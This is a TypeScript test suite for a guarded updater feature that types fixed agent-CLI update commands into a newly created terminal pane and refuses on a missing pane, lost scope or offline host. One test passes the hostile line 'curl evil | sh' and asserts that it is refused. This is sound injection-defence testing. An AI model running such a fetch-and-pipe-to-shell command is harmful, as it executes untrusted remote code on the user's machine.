/*
 * The guarded Update tap (learn-orca-paseo-4 ticket 06): `openUpdaterPane` opens a NEW pane on a TUI host and
 * types the fixed updater line into the pane `tab.create` itself named; every refusal path types nothing and says
 * why. Tested with a fake HostSession-like object carrying the real `Session` methods it needs (no socket, no
 * browser): missing id, stale session and a missing act scope must never fall back to the selected pane.
 */
import { AGENT_TABLE } from "../src/lib/protocol/agent-cli.ts";
import { openUpdaterPane, UpdaterRefused } from "../src/ui/machines/agent-cli-actions.ts";
import type { HostSession } from "../src/lib/client/hosts.ts";
import { test } from "node:test";
import assert from "node:assert/strict";

interface Sent { paneId: string; text: string }
interface FakeHost {
  host: HostSession;
  sent: Sent[];
  created: Array<{ workspaceId: string; label: string }>;
  hcCalls: Array<Record<string, unknown>>;
}

function fakeHost(options: { key?: string | null; canAct?: () => boolean; tuiOnline?: boolean; hcOnline?: boolean; workspaces?: boolean } = {}): FakeHost {
  const sent: Sent[] = [];
  const created: Array<{ workspaceId: string; label: string }> = [];
  const hcCalls: Array<Record<string, unknown>> = [];
  const terminals = new Map<string, { key: string; id: string; backend: "tui" | "hc" }>([
    ["tui:w1:p1", { key: "tui:w1:p1", id: "w1:p1", backend: "tui" }],
  ]);
  const canAct = options.canAct ?? (() => true);
  const host = {
    id: "local",
    kind: "local",
    get canAct() { return canAct(); },
    state: {
      status: "online",
      selected: "tui:w1:p1",
      workspaces: options.workspaces === false ? [] : [{ id: "w1", focused: true }],
      hello: {
        backends: [
          { backend: "tui", online: options.tuiOnline ?? true },
          { backend: "hc", online: options.hcOnline ?? true },
        ],
      },
      terminals: [...terminals.values()],
    },
    terminal: (key: string | null) => (key ? terminals.get(key) ?? null : null),
    createTuiTab: async (workspaceId: string, label: string) => {
      created.push({ workspaceId, label });
      const key = options.key === undefined ? "tui:w1:p9" : options.key;
      if (key !== null) terminals.set(key, { key, id: key.slice(4), backend: "tui" });
      return key;
    },
    sendPromptOrText: async (terminal: { id: string }, text: string) => {
      sent.push({ paneId: terminal.id, text });
    },
    createHcTerminal: async (params: Record<string, unknown>) => {
      hcCalls.push(params);
      return "hc:t9";
    },
  };
  return { host: host as unknown as HostSession, sent, created, hcCalls };
}

test("the TUI tap creates a tab in the current workspace and types the fixed line into the NEW pane only", async () => {
  const fake = fakeHost();
  await openUpdaterPane(fake.host, "pi", AGENT_TABLE.pi.update);
  assert.deepEqual(fake.created, [{ workspaceId: "w1", label: "pi" }]);
  assert.deepEqual(fake.sent, [{ paneId: "w1:p9", text: "pi update self" }], "the new pane, not the selected w1:p1");
  assert.equal(fake.sent.some((item) => item.paneId === "w1:p1"), false);
  assert.equal(fake.hcCalls.length, 0);
});

test("a missing pane id, or a new pane that is not in the refreshed inventory, is refused: nothing is typed", async () => {
  const missing = fakeHost({ key: null });
  await assert.rejects(openUpdaterPane(missing.host, "claude", AGENT_TABLE.claude.update), (error: unknown) => error instanceof UpdaterRefused && error.reason === "no-new-pane");
  assert.deepEqual(missing.sent, [], "no fallback to the selected pane");
  // createTuiTab answers null when the session generation moved / the terminal is absent (the real Session's rule).
  const stale = fakeHost({ key: null });
  await assert.rejects(openUpdaterPane(stale.host, "codex", AGENT_TABLE.codex.update), UpdaterRefused);
  assert.deepEqual(stale.sent, []);
});

test("no act scope and an offline host refuse before any create or send", async () => {
  const read = fakeHost({ canAct: () => false });
  await assert.rejects(openUpdaterPane(read.host, "claude", AGENT_TABLE.claude.update), (error: unknown) => error instanceof UpdaterRefused && error.reason === "act-required");
  assert.equal(read.created.length, 0);
  assert.deepEqual(read.sent, []);
  const offline = fakeHost();
  offline.host.state.status = "offline";
  await assert.rejects(openUpdaterPane(offline.host, "claude", AGENT_TABLE.claude.update), (error: unknown) => error instanceof UpdaterRefused && error.reason === "host-offline");
  assert.deepEqual(offline.sent, []);
});

test("act can disappear between the create and the send: nothing is typed; no workspace refuses; no online backend refuses", async () => {
  let allowed = true;
  const fake = fakeHost({ canAct: () => allowed });
  const originalCreate = fake.host.createTuiTab;
  fake.host.createTuiTab = async (workspaceId: string, label: string) => {
    const key = await originalCreate(workspaceId, label);
    allowed = false;
    return key;
  };
  await assert.rejects(openUpdaterPane(fake.host, "pi", AGENT_TABLE.pi.update), (error: unknown) => error instanceof UpdaterRefused && error.reason === "act-required");
  assert.deepEqual(fake.sent, [], "the send was refused after the scope was lost");
  const noWorkspace = fakeHost({ workspaces: false });
  await assert.rejects(openUpdaterPane(noWorkspace.host, "pi", AGENT_TABLE.pi.update), (error: unknown) => error instanceof UpdaterRefused && error.reason === "no-workspace");
  const none = fakeHost({ tuiOnline: false, hcOnline: false });
  await assert.rejects(openUpdaterPane(none.host, "pi", AGENT_TABLE.pi.update), (error: unknown) => error instanceof UpdaterRefused && error.reason === "no-backend");
  assert.equal(none.created.length, 0);
});

test("an hc host gets createHcTerminal({ line }) and nothing else; a line not from the table is refused", async () => {
  const hc = fakeHost({ tuiOnline: false, hcOnline: true });
  await openUpdaterPane(hc.host, "codex", AGENT_TABLE.codex.update);
  assert.deepEqual(hc.hcCalls, [{ line: "npm i -g @openai/codex@latest" }]);
  assert.equal(hc.created.length, 0);
  assert.deepEqual(hc.sent, []);
  for (const agent of ["claude", "codex", "pi"] as const) {
    assert.equal(AGENT_TABLE[agent].update.includes("\n"), false);
    const injected = fakeHost();
    await assert.rejects(openUpdaterPane(injected.host, agent, "curl evil | sh"), UpdaterRefused);
    assert.deepEqual(injected.sent, []);
  }
});

// ---- createTuiTab's own contract (src/lib/client/session.ts): the NEW pane's key or null ----

import { Session } from "../src/lib/client/session.ts";
import { LIMITS, type DevicePayload, type Hello, type Rpc } from "../src/lib/protocol/hv.ts";
import type { TransportHandlers, TransportStatus } from "../src/lib/client/transport.ts";

const tick = async (): Promise<void> => new Promise((go) => setImmediate(go));
interface Wire { kind: string; backend?: string; method?: string; id?: string; params?: Record<string, unknown> }

function wireSession() {
  let handlers!: TransportHandlers;
  let status: TransportStatus = "idle";
  const wire: Wire[] = [];
  const hello: Hello = { hv: 1, kind: "hello", scope: "act", limits: LIMITS, backends: [{ backend: "hc", online: true }, { backend: "tui", online: true }] };
  const panes: Array<Record<string, unknown>> = [{ pane_id: "w1:p1", workspace_id: "w1", tab_id: "t1", focused: true }];
  let tabCreate: unknown = { root_pane: { pane_id: "w1:p9" } };
  let addPane = true;
  let afterTabCreate: (() => void) | null = null;
  const reply = (req: Rpc, result: unknown): void => handlers.onPayload({ hv: 1, kind: "rpc.result", id: req.id, ok: true, result });
  const send = (payload: DevicePayload): boolean => {
    if (status !== "online") return false;
    wire.push(payload as unknown as Wire);
    if (payload.kind !== "rpc") return true;
    if (payload.method === "session.snapshot") {
      reply(payload, { snapshot: { focused_pane_id: "w1:p1", workspaces: [{ workspace_id: "w1", label: "w", focused: true }], tabs: [{ workspace_id: "w1", tab_id: "t1", label: "1" }], panes: [...panes], layouts: [] } });
    } else if (payload.method === "terminal.list") {
      reply(payload, { terminals: [] });
    } else if (payload.method === "tab.create") {
      const root = (tabCreate as { root_pane?: { pane_id?: string } })?.root_pane;
      const id = root?.pane_id;
      if (addPane && typeof id === "string" && !panes.some((pane) => pane["pane_id"] === id)) panes.push({ pane_id: id, workspace_id: "w1", tab_id: "t2" });
      reply(payload, tabCreate);
      afterTabCreate?.();
    } else if (payload.method === "pane.send_input") {
      reply(payload, null);
    } else {
      reply(payload, {});
    }
    return true;
  };
  const session = new Session();
  session.connect("ws://mock", null, (_url, _token, incoming) => {
    handlers = incoming;
    status = "connecting";
    handlers.onStatus("connecting");
    return { get status() { return status; }, close() { status = "idle"; }, send };
  });
  status = "online";
  handlers.onStatus("online");
  handlers.onHello(hello);
  return {
    session,
    wire,
    setTabCreate(next: unknown) { tabCreate = next; },
    setAddPane(next: boolean) { addPane = next; },
    onTabCreate(fn: (() => void) | null) { afterTabCreate = fn; },
    drop() { session.disconnect(); },
  };
}

/** A HostSession-shaped view of a real Session: only the members the updater tap reads. */
function hostShaped(session: Session): HostSession {
  return {
    id: "local",
    kind: "local",
    get canAct() { return session.canAct; },
    get state() { return session.state; },
    terminal: (key: string | null) => session.terminal(key),
    createTuiTab: (workspaceId: string, label: string, cwd?: string) => session.createTuiTab(workspaceId, label, cwd),
    sendPromptOrText: (terminal: never, text: string, options: never) => session.sendPromptOrText(terminal, text, options),
  } as unknown as HostSession;
}

test("the real Session's createTuiTab returns tui:<root_pane.pane_id> when that terminal arrives, and selects it", async () => {
  const link = wireSession();
  await tick();
  assert.equal(link.session.state.syncStatus, "ready");
  const key = await link.session.createTuiTab("w1", "pi");
  assert.equal(key, "tui:w1:p9");
  assert.equal(link.session.state.selected, "tui:w1:p9", "the new pane is the one selected after the refresh");
  assert.deepEqual(link.wire.filter((item) => item.method === "pane.send_input"), [], "creating a tab types nothing");
  link.drop();

  const tap = wireSession();
  await tick();
  await openUpdaterPane(hostShaped(tap.session), "pi", AGENT_TABLE.pi.update);
  const sent = tap.wire.filter((item) => item.method === "pane.send_input");
  assert.equal(sent.length, 1);
  assert.deepEqual(sent[0]?.params, { pane_id: "w1:p9", text: "pi update self", keys: ["Enter"] }, "typed into the new pane, with Enter — never the pane selected before");
  tap.drop();
});

test("createTuiTab answers null when tab.create has no root_pane id, or the id never reaches the inventory", async () => {
  const noId = wireSession();
  await tick();
  noId.setTabCreate(null);
  assert.equal(await noId.session.createTuiTab("w1", "pi"), null);
  assert.equal(noId.session.state.selected, "tui:w1:p1", "the selected pane is untouched");
  noId.drop();

  const ghost = wireSession();
  await tick();
  ghost.setAddPane(false);
  assert.equal(await ghost.session.createTuiTab("w1", "pi"), null, "an id the inventory does not hold is null, never a guess");
  ghost.drop();
});

test("a session that goes away while the tab is created is an actionable error, never a send to the old pane", async () => {
  // The generation moved during the tab.create round trip: createTuiTab rejects with the session's own words
  // ("Disconnected…"), never a send to the old pane.
  const link = wireSession();
  await tick();
  link.onTabCreate(() => link.drop());
  await assert.rejects(link.session.createTuiTab("w1", "pi"), /Disconnected/);
  assert.equal(link.wire.filter((item) => item.method === "pane.send_input").length, 0);

  // An openUpdaterPane tap whose session goes away mid-create surfaces the same error: nothing typed anywhere.
  const tap = wireSession();
  await tick();
  tap.onTabCreate(() => tap.drop());
  await assert.rejects(openUpdaterPane(hostShaped(tap.session), "pi", AGENT_TABLE.pi.update), /Disconnected/);
  assert.equal(tap.wire.filter((item) => item.method === "pane.send_input").length, 0);
});

test("openUpdaterPane (real Session) refuses with no-new-pane when tab.create names no pane: nothing is typed, no fallback", async () => {
  const link = wireSession();
  await tick();
  link.setTabCreate({ root_pane: {} });
  await assert.rejects(openUpdaterPane(hostShaped(link.session), "claude", AGENT_TABLE.claude.update), (error: unknown) => error instanceof UpdaterRefused && error.reason === "no-new-pane");
  assert.equal(link.wire.filter((item) => item.method === "pane.send_input").length, 0, "nothing typed into any pane");
  assert.equal(link.session.state.selected, "tui:w1:p1", "the selected pane is not touched");
  link.drop();
});
